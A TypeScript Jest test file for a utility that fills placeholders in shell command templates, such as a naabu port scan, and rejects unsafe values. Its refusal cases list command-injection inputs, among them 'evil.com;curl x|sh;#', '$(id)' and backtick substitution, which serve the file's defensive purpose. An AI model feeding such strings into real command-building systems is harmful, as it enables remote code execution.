import bindingCommand, {
  isSafeCommandValue,
  UnsafeCommandValueError,
} from './binding-command.util';

describe('bindingCommand', () => {
  it('fills every placeholder with a safe value', () => {
    expect(
      bindingCommand('naabu -host {{value}} -p {{port}} && echo {{value}}', {
        value: 'sub.example.com',
        port: '443',
      }),
    ).toBe('naabu -host sub.example.com -p 443 && echo sub.example.com');
  });

  it.each([
    'example.com',
    'a_b.example.com',
    '93.184.216.34',
    '10.0.0.0/24',
    'example.com:8443',
    '2606:4700::1111',
    '[2606:4700::1111]:443',
    '::1',
  ])('accepts %s', (value) => {
    expect(isSafeCommandValue(value)).toBe(true);
    expect(bindingCommand('x {{value}}', { value })).toBe(`x ${value}`);
  });

  it.each([
    'evil.com;curl x|sh;#',
    '$(id).example.com',
    '`id`.example.com',
    'a b',
    'a&b',
    'a>b',
    "a'b",
    'a"b',
    '*.example.com',
    'a?b',
    '%PATH%',
    '-oevil',
    'http://x/?a=1&b=2',
    '',
    'a\nb',
    'a'.repeat(301),
  ])('refuses %j', (value) => {
    expect(isSafeCommandValue(value)).toBe(false);
    expect(() => bindingCommand('x {{value}}', { value })).toThrow(
      UnsafeCommandValueError,
    );
  });

  it('does not expand $& replacement patterns', () => {
    // Unsafe anyway, but the replacement must never be interpreted.
    expect(() => bindingCommand('x {{value}}', { value: '$&' })).toThrow(
      UnsafeCommandValueError,
    );
  });

  it('leaves placeholders without a value untouched', () => {
    expect(bindingCommand('x {{value}} {{port}}', { value: 'a.com' })).toBe(
      'x a.com {{port}}',
    );
  });
});
